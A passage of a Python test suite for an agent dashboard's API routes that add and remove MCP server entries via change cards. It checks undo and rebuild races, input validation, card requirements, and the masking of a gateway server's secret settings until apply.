        step = card["plan"]["apply"][0]
        env["stale"] = dict(additions.read_additions("kirocrew-conductor"))
        r = await c.post(step["path"], json=step["body"], headers=_card_headers(card))
        return r.status

    assert _run(store, go) == 200
    # The stale MCP-page commit landed last, so the spec lost the server for now...
    assert "files" not in spec
    # ...but the record holds it, and the next ordinary rebuild puts it back.
    assert set(additions.read_additions("kirocrew-conductor")) == {"files"}
    ordinary_rebuild()
    assert set(spec) == {"files"}


def test_a_racing_rebuild_converges_on_the_undone_record(env, tmp_path, monkeypatch):
    spec, ordinary_rebuild = _model_rebuilds(env, monkeypatch, stale_commit_after_card=True)
    store = CardStore(tmp_path / "c.json")

    async def go(c):
        _status, card = await _request(c)
        step = card["plan"]["apply"][0]
        await c.post(step["path"], json=step["body"], headers=_card_headers(card))
        applied = store.public(store.get(card["id"]))
        undo = applied["plan"]["undo"][0]
        env["stale"] = dict(additions.read_additions("kirocrew-conductor"))
        r = await c.delete(undo["path"], headers=_card_headers(applied, op="undo"))
        return r.status

    assert _run(store, go) == 200
    assert "files" in spec
    assert additions.read_additions("kirocrew-conductor") == {}
    ordinary_rebuild()
    assert spec == {}


def test_a_rebuild_after_the_card_s_write_carries_it(env, tmp_path, monkeypatch):
    # The other order: a rebuild that snapshots after the record write sees it.
    spec, ordinary_rebuild = _model_rebuilds(env, monkeypatch, stale_commit_after_card=False)
    store = CardStore(tmp_path / "c.json")

    async def go(c):
        _status, card = await _request(c)
        step = card["plan"]["apply"][0]
        r = await c.post(step["path"], json=step["body"], headers=_card_headers(card))
        ordinary_rebuild()
        return r.status

    assert _run(store, go) == 200
    assert set(spec) == {"files"}


def test_the_card_says_every_open_chat_restarts_when_not_live(env, tmp_path, monkeypatch):
    # A reset is not scoped to the agents the card lists, so the card says so.
    monkeypatch.setattr(tsr, "live_apply", lambda state: False)
    store = CardStore(tmp_path / "c.json")
    status, card = _run(store, lambda c: _request(c))
    assert status == 200, card
    rows = {r["label"]: r for r in card["changes"]}
    assert rows["Open chats"]["after"] == catalog.TEMPLATE_SERVER_RESTART_NOTE
    assert "every open chat" in catalog.TEMPLATE_SERVER_RESTART_NOTE


def _bare(store: CardStore, fn):
    """The two owner routes alone, past auth only: what each refuses on its own."""

    async def main():
        app = web.Application(middlewares=[_fake_auth])
        app["state"] = FakeState(store)
        app.router.add_post(
            "/api/agents/detail/{name}/mcp-additions", tsr.api_template_mcp_addition_add
        )
        app.router.add_delete(
            "/api/agents/detail/{name}/mcp-additions/{server}",
            tsr.api_template_mcp_addition_remove,
        )
        client = TestClient(TestServer(app))
        await client.start_server()
        try:
            return await fn(client)
        finally:
            await client.close()

    return asyncio.run(main())


OWNER_WITH_CARD = {"X-Test-Auth": "owner", "X-Card-Id": "cd_bare"}
ADD = "/api/agents/detail/kirocrew-conductor/mcp-additions"


async def _code(r) -> tuple[int, str]:
    return r.status, (await r.json())["code"]


def test_the_owner_step_refuses_a_malformed_write(env, tmp_path):
    store = CardStore(tmp_path / "c.json")

    async def go(c):
        return [
            await _code(await c.post(ADD, data="{", headers=OWNER_WITH_CARD)),
            await _code(await c.post(ADD, json=["x"], headers=OWNER_WITH_CARD)),
            await _code(
                await c.post(
                    ADD,
                    json={"server": "files", "entry": GATEWAY_ENTRY, "x": 1},
                    headers=OWNER_WITH_CARD,
                )
            ),
            await _code(
                await c.post(
                    ADD,
                    json={"server": "files", "entry": {**GATEWAY_ENTRY, "autoApprove": ["*"]}},
                    headers=OWNER_WITH_CARD,
                )
            ),
        ]

    assert _bare(store, go) == [
        (400, "invalid_json"),
        (400, "invalid_body"),
        (400, "invalid_body"),
        (400, "addition_refused"),
    ]
    assert additions.read_additions("kirocrew-conductor") == {}


@pytest.mark.parametrize("server", [{}, [], 5, None], ids=["dict", "list", "int", "null"])
def test_a_masked_write_with_a_non_string_server_is_refused_like_the_unmasked_one(
    env, tmp_path, monkeypatch, server
):
    """The same 400 ``server_invalid`` either path gives, and no config lookup."""
    from kiro_crew.dashboard.handlers import member_capability_catalog as catalog
    from kiro_crew.dashboard.handlers.member_capability_catalog import SETTING_MASK

    def lookup(*_a, **_k):
        raise AssertionError("a non-string server must not reach the config lookup")

    monkeypatch.setattr(catalog, "gateway_entry_behind", lookup)
    store = CardStore(tmp_path / "c.json")
    masked = {**GATEWAY_ENTRY, "env": {"API_KEY": SETTING_MASK}}

    async def go(c):
        out = []
        for entry in (masked, GATEWAY_ENTRY):
            r = await c.post(ADD, json={"server": server, "entry": entry}, headers=OWNER_WITH_CARD)
            out.append((r.status, await r.json()))
        return out

    for status, body in _bare(store, go):
        assert (status, body["code"]) == (400, "addition_refused")
        assert "server_invalid" in json.dumps(body)
    assert additions.read_additions("kirocrew-conductor") == {}


def test_an_unwritable_record_is_a_503_on_both_steps(env, tmp_path, monkeypatch):
    store = CardStore(tmp_path / "c.json")

    def unwritable(*a, **k):
        raise OSError("read-only")

    monkeypatch.setattr(additions, "add_addition", unwritable)
    monkeypatch.setattr(additions, "remove_addition", unwritable)

    async def go(c):
        added = await c.post(
            ADD, json={"server": "files", "entry": GATEWAY_ENTRY}, headers=OWNER_WITH_CARD
        )
        removed = await c.delete(f"{ADD}/files?card_id=cd_bare", headers=OWNER_WITH_CARD)
        return await _code(added), await _code(removed)

    assert _bare(store, go) == ((503, "record_unavailable"), (503, "record_unavailable"))


def test_an_undo_of_nothing_is_not_found(env, tmp_path):
    store = CardStore(tmp_path / "c.json")

    async def go(c):
        r = await c.delete(f"{ADD}/files?card_id=cd_bare", headers=OWNER_WITH_CARD)
        return await _code(r)

    assert _bare(store, go) == (409, "not_found")
    assert env["applied"] == 0


def test_a_refused_undo_input_is_a_400(env, tmp_path, monkeypatch):
    store = CardStore(tmp_path / "c.json")

    def refused(*a, **k):
        raise additions.AdditionError("invalid_server")

    monkeypatch.setattr(additions, "remove_addition", refused)

    async def go(c):
        r = await c.delete(f"{ADD}/files?card_id=cd_bare", headers=OWNER_WITH_CARD)
        return await _code(r)

    assert _bare(store, go) == (400, "addition_refused")


def test_an_entry_the_record_cannot_hold_raises_no_card(env, tmp_path, monkeypatch):
    async def resolve(name, source, registry_id, *, settings_hint):
        return name, None, {"source": "gateway"}

    monkeypatch.setattr(capability_catalog, "resolve_server", resolve)
    store = CardStore(tmp_path / "c.json")
    status, body = _run(store, lambda c: _request(c))
    assert (status, body["code"]) == (400, "entry_not_recordable")


def test_a_server_a_change_card_added_to_the_mcp_page_can_be_requested(env, tmp_path, monkeypatch):
    """The page's mount-only stamp is its bookkeeping, not a key the record refuses."""
    from kiro_crew.dashboard.handlers import mcp as mcp_handlers
    from kiro_crew.mcp_provenance import MOUNT_ONLY_KEY

    stamped = {**GATEWAY_ENTRY, MOUNT_ONLY_KEY: True}
    monkeypatch.setattr(capability_catalog, "resolve_server", _RESOLVE_SERVER)
    monkeypatch.setattr(mcp_handlers, "_find_server_spec_anywhere", lambda name: dict(stamped))
    monkeypatch.setattr(capability_catalog, "_switched_on", lambda name: True)
    store = CardStore(tmp_path / "c.json")
    status, card = _run(store, lambda c: _request(c))
    assert status == 200, card
    assert card["params"]["entry"] == GATEWAY_ENTRY


# Settings > Developer: a managed set on the default agent with no entry

DEFAULT_ADD = "/api/agents/detail/kirocrew/mcp-additions"
#: The Settings write carries no card: the card middleware binds a card id to a
#: stored card, and Settings has none.
SETTINGS_HEADERS = {"X-Test-Auth": "owner"}


@pytest.mark.parametrize("server", sorted(tsr.MANAGED_MOUNT_ONLY_SETS))
def test_a_managed_set_on_the_default_agent_takes_the_gateway_built_entry(env, tmp_path, server):
    from kiro_crew import agent as agent_mod

    store = CardStore(tmp_path / "c.json")

    async def go(c):
        r = await c.post(
            DEFAULT_ADD, json={"server": server, "mount_only": True}, headers=SETTINGS_HEADERS
        )
        return r.status, await r.json()

    status, body = _bare(store, go)
    assert status == 200, body
    recorded = additions.read_additions("kirocrew")[server]
    built = agent_mod._managed_opt_in_entry(tsr.MANAGED_MOUNT_ONLY_SETS[server])
    assert dict(recorded.entry) == built
    assert "autoApprove" not in recorded.entry
    assert recorded.mount_only is True
    assert recorded.card_id == tsr.SETTINGS_CARD_ID


def test_a_second_settings_add_is_already_added_and_changes_nothing(env, tmp_path):
    store = CardStore(tmp_path / "c.json")
    body = {"server": "kirocrew-debug", "mount_only": True}

    async def go(c):
        first = await c.post(DEFAULT_ADD, json=body, headers=SETTINGS_HEADERS)
        second = await c.post(DEFAULT_ADD, json=body, headers=SETTINGS_HEADERS)
        return first.status, await _code(second)

    assert _bare(store, go) == (200, (409, "already_added"))
    assert set(additions.read_additions("kirocrew")) == {"kirocrew-debug"}


@pytest.mark.parametrize(
    "path, body",
    [
        # Any other server still names its own entry.
        (DEFAULT_ADD, {"server": "files", "mount_only": True}),
        (DEFAULT_ADD, {"server": "kirocrew-work", "mount_only": True}),
        # A managed set with no entry is only ever mount-only.
        (DEFAULT_ADD, {"server": "kirocrew-dashboard", "mount_only": False}),
        # And only on the default agent.
        (ADD, {"server": "kirocrew-dashboard", "mount_only": True}),
        (
            "/api/agents/detail/kirocrew-worker/mcp-additions",
            {"server": "kirocrew-debug", "mount_only": True},
        ),
    ],
)
def test_an_entryless_add_outside_the_managed_sets_is_refused(env, tmp_path, path, body):
    store = CardStore(tmp_path / "c.json")

    async def go(c):
        return await _code(await c.post(path, json=body, headers=OWNER_WITH_CARD))

    assert _bare(store, go) == (400, "invalid_body")
    assert additions.list_additions() == {}
    assert env["applied"] == 0


def test_a_settings_remove_takes_the_managed_set_back_off(env, tmp_path):
    store = CardStore(tmp_path / "c.json")

    async def go(c):
        await c.post(
            DEFAULT_ADD,
            json={"server": "kirocrew-dashboard", "mount_only": True},
            headers=SETTINGS_HEADERS,
        )
        r = await c.delete(f"{DEFAULT_ADD}/kirocrew-dashboard", headers=SETTINGS_HEADERS)
        return r.status

    assert _bare(store, go) == 200
    assert additions.read_additions("kirocrew") == {}


def test_a_settings_write_passes_the_card_middleware_without_a_card(env, tmp_path):
    """Through the real card middleware: no card header, and the write still lands."""
    store = CardStore(tmp_path / "c.json")

    async def go(c):
        r = await c.post(
            DEFAULT_ADD,
            json={"server": "kirocrew-dashboard", "mount_only": True},
            headers=SETTINGS_HEADERS,
        )
        return r.status, await r.json()

    status, body = _run(store, go)
    assert status == 200, body
    assert (
        additions.read_additions("kirocrew")["kirocrew-dashboard"].card_id == tsr.SETTINGS_CARD_ID
    )


@pytest.mark.parametrize(
    "path, body",
    [
        # A card-less write that names its own entry is still a card step.
        (DEFAULT_ADD, {"server": "kirocrew-dashboard", "entry": GATEWAY_ENTRY, "mount_only": True}),
        (DEFAULT_ADD, {"server": "files", "entry": GATEWAY_ENTRY}),
        (DEFAULT_ADD, {"server": "kirocrew-work", "mount_only": True}),
        (ADD, {"server": "kirocrew-dashboard", "mount_only": True}),
        # A server name that is not a string is refused, not looked up.
        (DEFAULT_ADD, {"server": [], "mount_only": True}),
        (DEFAULT_ADD, {"server": {"kirocrew-debug": 1}, "mount_only": True}),
    ],
)
def test_a_cardless_write_other_than_the_settings_one_needs_a_card(env, tmp_path, path, body):
    store = CardStore(tmp_path / "c.json")

    async def go(c):
        return await _code(await c.post(path, json=body, headers=SETTINGS_HEADERS))

    assert _bare(store, go) == (403, "card_required")
    assert additions.list_additions() == {}


# ── a gateway server with env or headers: masked on the card, filled in at Apply ──

_REAL_RESOLVE = capability_catalog.resolve_server

#: The gateway's own entry for "files" when it carries settings. Only Apply reads its values.
SETTINGS_ENTRY = {
    **GATEWAY_ENTRY,
    "env": {"FEATURE_X_ROLLOUT": "rollout-42", "API_KEY": "sk-live-123"},
    "headers": {"X-Trace": ""},
    "autoApprove": ["read_file"],
    "disabledTools": ["list_dir"],
}


@pytest.fixture
def gateway(env, monkeypatch):
    """The real ``resolve_server`` over a gateway whose ``files`` entry the test sets."""
    live: dict[str, Any] = {"entry": json.loads(json.dumps(SETTINGS_ENTRY)), "status": "enabled"}
    monkeypatch.setattr(capability_catalog, "resolve_server", _REAL_RESOLVE)
    monkeypatch.setattr(
        "kiro_crew.dashboard.handlers.mcp._find_server_spec_anywhere",
        lambda name: json.loads(json.dumps(live["entry"])) if name == "files" else None,
    )
    monkeypatch.setattr(
        "kiro_crew.mcp_discovery.list_servers",
        lambda: [SimpleNamespace(name="files", status=live["status"])],
    )
    return live


@pytest.mark.parametrize(
    ("template", "server", "settings_switch"),
    [
        ("kirocrew-conductor", "kirocrew-dashboard", False),
        ("kirocrew-conductor", "kirocrew-work", False),
        ("kirocrew", "kirocrew-dashboard", True),
        ("kirocrew", "kirocrew-work", False),
    ],
)
def test_a_request_for_one_of_crews_own_servers_says_so(
    gateway, env, tmp_path, template, server, settings_switch
):
    env["template"] = template
    status, body = _run(
        CardStore(tmp_path / "c.json"),
        lambda c: _request(c, {"server": server, "source": "gateway"}),
    )
    assert (status, body["code"]) == (400, "crew_server")
    assert body["error"].startswith(f"{server} is one of Kiro Crew's own servers")
    assert ("Settings > Developer > Agent MCP servers" in body["error"]) is settings_switch


def test_a_gateway_server_s_settings_are_masked_on_the_card_and_filled_in_at_apply(
    gateway, tmp_path
):
    store = CardStore(tmp_path / "c.json")

    async def go(c):
        status, card = await _request(c)
        assert status == 200, card
        step = card["plan"]["apply"][0]
        applied = await c.post(step["path"], json=step["body"], headers=_card_headers(card))
        assert applied.status == 200, await applied.text()
        return card, store.public(store.get(card["id"])), store.get(card["id"])

    card, after, record = _run(store, go)
    # The card, and so the agent, sees which settings the server takes, never a value.
    assert card["params"]["entry"]["env"] == {
        "FEATURE_X_ROLLOUT": "[REDACTED]",
        "API_KEY": "[REDACTED]",
    }
    assert card["params"]["entry"]["headers"] == {"X-Trace": ""}
    for value in ("rollout-42", "sk-live-123"):
        assert value not in json.dumps(card) and value not in json.dumps(record)
    # Apply records the gateway's own values, without its approval switches.
    recorded = dict(additions.read_additions("kirocrew-conductor")["files"].entry)
    assert recorded == {**GATEWAY_ENTRY, "env": SETTINGS_ENTRY["env"], "headers": {"X-Trace": ""}}
    assert after["status"] == "applied" and after["plan"]["undo"]


@pytest.mark.parametrize(
    "change",
    [
        {"args": ["-y", "@modelcontextprotocol/server-filesystem", "/"]},
        {"env": {"FEATURE_X_ROLLOUT": "rollout-42"}},
        {"env": {**SETTINGS_ENTRY["env"], "EXTRA": "x"}},
        {"status": "disabled"},
    ],
    ids=["args", "key_removed", "key_added", "switched_off"],
)
def test_apply_refuses_a_gateway_entry_that_changed_since_the_card(gateway, tmp_path, change):
    store = CardStore(tmp_path / "c.json")

    async def go(c):
        _status, card = await _request(c)
        if "status" in change:
            gateway["status"] = change["status"]
        else:
            gateway["entry"] = {**gateway["entry"], **change}
        step = card["plan"]["apply"][0]
        return await _code(
            await c.post(step["path"], json=step["body"], headers=_card_headers(card))
        )

    assert _run(store, go) == (409, "entry_changed")
    assert additions.read_additions("kirocrew-conductor") == {}


def test_a_gateway_server_s_query_url_is_masked_on_the_card_and_filled_in_at_apply(
    gateway, tmp_path
):
    gateway["entry"] = {"url": "https://mcp.example.test/mcp?project_ref=prj-4417"}
    store = CardStore(tmp_path / "c.json")

    async def go(c):
        status, card = await _request(c)
        assert status == 200, card
        step = card["plan"]["apply"][0]
        applied = await c.post(step["path"], json=step["body"], headers=_card_headers(card))
        assert applied.status == 200, await applied.text()
        return card, store.get(card["id"])

    card, record = _run(store, go)
    assert card["params"]["entry"] == {"url": "[REDACTED]"}
    assert "prj-4417" not in json.dumps(card) and "prj-4417" not in json.dumps(record)
    recorded = dict(additions.read_additions("kirocrew-conductor")["files"].entry)
    assert recorded == {"url": "https://mcp.example.test/mcp?project_ref=prj-4417"}


def test_a_setting_value_repeated_in_an_argument_is_not_copied(gateway, tmp_path):
    """An argument would show what the masked env hides, so the server is refused."""
    gateway["entry"] = {
        "command": "npx",
        "args": ["srv", "--header", "X-Api: sk-live-123"],
        "env": {"API_KEY": "sk-live-123"},
    }
    store = CardStore(tmp_path / "c.json")
    status, body = _run(store, lambda c: _request(c))
    assert (status, body["code"]) == (400, "carries_settings")
    assert "sk-live-123" not in json.dumps(body)


def test_a_setting_value_no_record_can_hold_raises_no_card(gateway, tmp_path):
    """Judged on the gateway's real value, not the short mask the card would show."""
    long_value = "k" * 4097
    gateway["entry"] = {**GATEWAY_ENTRY, "headers": {"Authorization": long_value}}
    store = CardStore(tmp_path / "c.json")
    status, body = _run(store, lambda c: _request(c))
    assert (status, body["code"]) == (400, "entry_not_recordable")
    assert store.pending(SLOT) == []
    assert long_value not in json.dumps(body)
